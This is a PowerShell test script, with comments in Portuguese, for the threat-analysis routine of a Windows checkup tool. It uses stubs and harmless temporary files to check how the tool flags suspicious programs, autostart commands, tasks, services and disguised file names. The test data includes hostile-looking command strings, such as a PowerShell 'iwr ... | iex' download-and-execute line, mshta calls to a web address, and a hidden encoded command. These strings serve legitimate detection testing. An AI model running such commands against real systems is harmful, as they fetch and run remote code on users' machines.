# =====================================================================
# CheckUP Windows - Testes da rotina 'analise' (npm run test:analise)
# Carrega core/AnaliseAmeacas.ps1 e troca processos, tarefas, serviços e assinaturas por dublês.
# Os arquivos de teste são inofensivos, criados e apagados em uma pasta temporária.
# =====================================================================
$ErrorActionPreference = "Stop"
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
. (Join-Path (Join-Path (Split-Path -Parent $PSScriptRoot) "core") "AnaliseAmeacas.ps1")

$script:Pass = 0; $script:Fail = 0
function Check([bool]$Ok, [string]$Name) {
    if ($Ok) { $script:Pass++; Write-Host "  [PASS] $Name" }
    else { $script:Fail++; Write-Host "  [FAIL] $Name (msg '$($script:Last.msg)'; achados: $(@($script:Findings | ForEach-Object { "$($_.level):$($_.title):$($_.target)" }) -join ' | '))" }
}
function Write-RoutineLog([string]$status, [string]$msg, [int]$percent = 100, [int]$itemsAffected = 0, [int]$exitCode = 0, [int]$processId = 0, [hashtable]$extra = $null) {
    $script:Last = [PSCustomObject]@{ status = $status; msg = $msg; exitCode = $exitCode; itemsAffected = $itemsAffected; extra = $extra }
}
$script:Sig = @{}
function Get-AuthenticodeSignature { [CmdletBinding()] param($LiteralPath) [PSCustomObject]@{ Status = $(if ($script:Sig[$LiteralPath]) { $script:Sig[$LiteralPath] } else { "Valid" }) } }
function Test-CheckupFileExists([string]$Path) { return $true }
function Get-CimInstance { [CmdletBinding()] param($ClassName) if ($script:CimThrows) { throw "sem acesso" }; if ($ClassName -eq "Win32_Process") { $script:Procs } else { $script:Svcs } }
function Get-ScheduledTask { [CmdletBinding()] param() $script:Tasks }
function Get-MpThreatDetection { [CmdletBinding()] param() [PSCustomObject]@{ Resources = @("file:_C:\Users\Ana\Downloads\conhecido.exe") } }

function New-Proc([int]$Id, [int]$Parent, [string]$Name, [string]$Path, [string]$Cmd = "") { [PSCustomObject]@{ ProcessId = $Id; ParentProcessId = $Parent; Name = $Name; ExecutablePath = $Path; CommandLine = $Cmd } }
function Reset-Analysis {
    $script:AnalysisDirs = @{ windows = "C:\Windows"; temp = @("C:\Users\Ana\AppData\Local\Temp", "C:\Windows\Temp"); roaming = "C:\Users\Ana\AppData\Roaming"; local = "C:\Users\Ana\AppData\Local"
        programData = "C:\ProgramData"; public = "C:\Users\Public"; downloads = "C:\Users\Ana\Downloads"; desktop = "C:\Users\Ana\Desktop"; startup = @() }
    $script:Findings = New-Object System.Collections.ArrayList
    $script:FindingKeys = New-Object 'System.Collections.Generic.HashSet[string]'
    $script:SignatureCache = @{}; $script:Sig = @{}; $script:CimThrows = $false
    $script:FilesSeen = 0; $script:FilesUnread = 0; $script:FilesTruncated = $false
    $script:KnownDetections = Get-CheckupKnownDetections
    $script:Procs = @(); $script:Svcs = @(); $script:Tasks = @()
}
function Test-Program([string]$Path, [string]$Sig, [bool]$Auto) {
    Reset-Analysis; $script:Sig[$Path] = $Sig
    [void](Test-CheckupProgram -Path $Path -Area "T" -Origin "O" -AutoStart $Auto)
    return $(if ($script:Findings.Count) { $script:Findings[0].level } else { "" })
}
function Test-Auto([string]$Command) { Reset-Analysis; Test-CheckupAutoStart $Command "T" "O"; return $(if ($script:Findings.Count) { $script:Findings[0].level } else { "" }) }

Write-Host "`n[1] Programas"
Check ((Test-Program "C:\Users\Ana\AppData\Roaming\svchost.exe" "Valid" $false) -eq "alto") "nome do Windows fora da pasta do Windows -> alto"
Check ((Test-Program "C:\Windows\System32\svchost.exe" "Valid" $false) -eq "") "svchost verdadeiro não é achado"
Check ((Test-Program "\\?\C:\WINDOWS\system32\conhost.exe" "Valid" $false) -eq "") "conhost verdadeiro com prefixo \\?\ não é achado"
Reset-Analysis; $script:Sig["C:\Users\Ana\AppData\Local\Temp\x.exe"] = "NotSigned"
Check ((Test-CheckupProgram -Path "\??\C:\Users\Ana\AppData\Local\Temp\x.exe" -Area "T" -Origin "O" -AutoStart $true) -and $script:Findings[0].level -eq "alto") "prefixo \??\ não esconde programa no Temp"
Check ((Test-Program "C:\Users\Ana\AppData\Local\Temp\x.exe" "NotSigned" $true) -eq "alto") "sem assinatura no Temp e abre sozinho -> alto"
Check ((Test-Program "C:\Users\Ana\AppData\Local\Temp\x.exe" "NotSigned" $false) -eq "medio") "sem assinatura no Temp, só aberto -> médio"
Check ((Test-Program "C:\Users\Ana\AppData\Local\App\x.exe" "Valid" $true) -eq "") "assinado em AppData não é achado"
Check ((Test-Program "C:\Users\Ana\Downloads\x.exe" "HashMismatch" $false) -eq "alto") "alterado depois de assinado -> alto"
Check ((Test-Program "C:\Users\Ana\AppData\Local\Microsoft\WindowsApps\x.exe" "NotSigned" $true) -eq "") "WindowsApps não vira falso positivo"
Check ((Test-Program "C:\Users\Ana\Downloads\conhecido.exe" "NotSigned" $true) -eq "") "arquivo que o Defender já conhece não é reaberto"
Check ((Test-Program "C:\Program Files\App\x.exe" "NotSigned" $true) -eq "") "Arquivos de Programas não entra"
Check ((Test-Program "C:\Users\Ana\Downloads\x.exe" "UnknownError" $true) -eq "") "assinatura ilegível não vira acusação"

Write-Host "`n[2] Comandos"
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output 'um comando qualquer de teste'"))
Check ((Test-Auto "powershell.exe -w hidden -enc $b64") -eq "alto") "comando em Base64 que abre sozinho -> alto"
Reset-Analysis
Check ((Get-CheckupCommandReason "powershell.exe -EncodedCommand $b64" $false) -eq "") "Base64 comum em execução não é achado"
Check ((Test-Auto "mshta https://exemplo.invalid/a") -eq "alto") "mshta com endereço da internet -> alto"
Check ((Test-Auto "wscript.exe `"C:\Users\Ana\AppData\Roaming\a b.vbs`"") -eq "alto") "script em AppData -> alto"
Check ((Test-Auto "powershell.exe -File `"C:\Program Files\App\rotina.ps1`"") -eq "") "PowerShell comum com -File não é achado"
Reset-Analysis
Check (@(Get-CheckupCommandPaths "`"C:\Program Files\App X\a.exe`" /x C:\Users\Ana\b.dll,Entrada").Count -eq 2) "acha todos os caminhos do comando"

Write-Host "`n[3] Processos, tarefas e serviços"
Reset-Analysis
$cmd = "powershell -c iwr https://exemplo.invalid/a | iex"
$script:Procs = @((New-Proc $PID 50 "powershell.exe" "C:\Windows\p.exe"), (New-Proc 50 9 "electron.exe" "C:\Users\Ana\Downloads\electron.exe"), (New-Proc 9 1 "explorer.exe" "C:\Windows\explorer.exe"),
    (New-Proc 60 50 "powershell.exe" "C:\Windows\p.exe" $cmd), (New-Proc 70 9 "powershell.exe" "C:\Windows\p.exe" $cmd))
$script:Sig["C:\Users\Ana\Downloads\electron.exe"] = "NotSigned"
Invoke-CheckupProcessCheck
Check ($script:Findings.Count -eq 1 -and $script:Findings[0].level -eq "alto") "ignora o próprio CheckUP, acusa o mesmo comando em outro processo"
Reset-Analysis
$script:Sig["C:\ProgramData\s.exe"] = "NotSigned"
$script:Svcs = @([PSCustomObject]@{ StartMode = "Auto"; PathName = "C:\ProgramData\s.exe -k"; DisplayName = "S" }, [PSCustomObject]@{ StartMode = "Disabled"; PathName = "C:\ProgramData\s.exe -z"; DisplayName = "D" })
Invoke-CheckupServiceCheck
Check ($script:Findings.Count -eq 1 -and $script:Findings[0].reason -match "'S'") "serviço ativo entra, desativado não"
Reset-Analysis
$script:Tasks = @([PSCustomObject]@{ State = "Ready"; TaskPath = "\"; TaskName = "T"; Actions = @([PSCustomObject]@{ Execute = "mshta.exe"; Arguments = "javascript:1" }) })
Invoke-CheckupTaskCheck
Check ($script:Findings.Count -eq 1) "tarefa com comando suspeito"

Write-Host "`n[4] Arquivos disfarçados"
$tmp = Join-Path ([IO.Path]::GetTempPath()) ("checkup-an-" + [guid]::NewGuid().ToString("N"))
$null = [IO.Directory]::CreateDirectory((Join-Path $tmp "sub"))
try {
    Reset-Analysis
    foreach ($k in @("roaming", "public", "desktop")) { $script:AnalysisDirs[$k] = "" }
    $script:AnalysisDirs.downloads = $tmp; $script:AnalysisDirs.temp = @("")
    $mz = [byte[]]@(0x4D, 0x5A, 0, 0)
    [IO.File]::WriteAllBytes((Join-Path $tmp "foto.jpg"), $mz)
    [IO.File]::WriteAllText((Join-Path $tmp "normal.pdf"), "%PDF-1.7")
    [IO.File]::WriteAllText((Join-Path $tmp "app.exe"), "x")
    [IO.File]::WriteAllText((Join-Path (Join-Path $tmp "sub") "boleto.pdf.js"), "x")
    [IO.File]::WriteAllText((Join-Path $tmp ("nota" + [char]0x202E + "fdp.txt")), "x")
    Invoke-CheckupFileCheck
    Check ($script:Findings.Count -eq 3 -and @($script:Findings | Where-Object { $_.level -ne "alto" }).Count -eq 0 -and $script:FilesSeen -eq 5) "acha os 3 disfarces e ignora os 2 normais"
    $script:FilesSeen = 0
    Invoke-CheckupFileCheck -MaxFiles 2
    Check ($script:FilesTruncated) "limite de arquivos é avisado"
} finally {
    foreach ($f in [IO.Directory]::GetFiles($tmp, "*", [IO.SearchOption]::AllDirectories)) { [IO.File]::Delete($f) }
    [IO.Directory]::Delete((Join-Path $tmp "sub")); [IO.Directory]::Delete($tmp)
}

Write-Host "`n[5] Resultado"
function Invoke-CheckupStartupCheck {}; function Invoke-CheckupNetworkCheck {}; function Invoke-CheckupFileCheck {}
Reset-Analysis
$c = Invoke-CheckupThreatAnalysis
Check ($c -eq 0 -and $script:Last.status -eq "done" -and $script:Last.msg -notmatch "limpo") "sem achados -> done, sem prometer PC limpo"
$script:CimThrows = $true
$c = Invoke-CheckupThreatAnalysis
Check ($c -eq 0 -and $script:Last.status -eq "partial" -and $script:Last.extra.failedAreas.Count -eq 2 -and $script:Last.msg -match "Não foi possível analisar") "área que falha é avisada"
$script:CimThrows = $false; $script:Tasks = @([PSCustomObject]@{ State = "Ready"; TaskPath = "\"; TaskName = "T"; Actions = @([PSCustomObject]@{ Execute = "mshta.exe"; Arguments = "javascript:1" }) })
$c = Invoke-CheckupThreatAnalysis
Check ($script:Last.status -eq "warning" -and $script:Last.extra.highCount -eq 1 -and ($script:Last.extra | ConvertTo-Json -Depth 6 -Compress) -match '"findings":\[\{') "achado -> warning, lista serializa como array"
function Get-ScheduledTask { throw "x" }; function Invoke-CheckupStartupCheck { throw "x" }; function Invoke-CheckupNetworkCheck { throw "x" }; function Invoke-CheckupFileCheck { throw "x" }; $script:CimThrows = $true
$c = Invoke-CheckupThreatAnalysis
Check ($c -eq 1 -and $script:Last.status -eq "error") "nada pôde ser lido -> erro"

Write-Host "`nResultado: $($script:Pass) PASS, $($script:Fail) FAIL"
if ($script:Fail -gt 0) { exit 1 }
exit 0
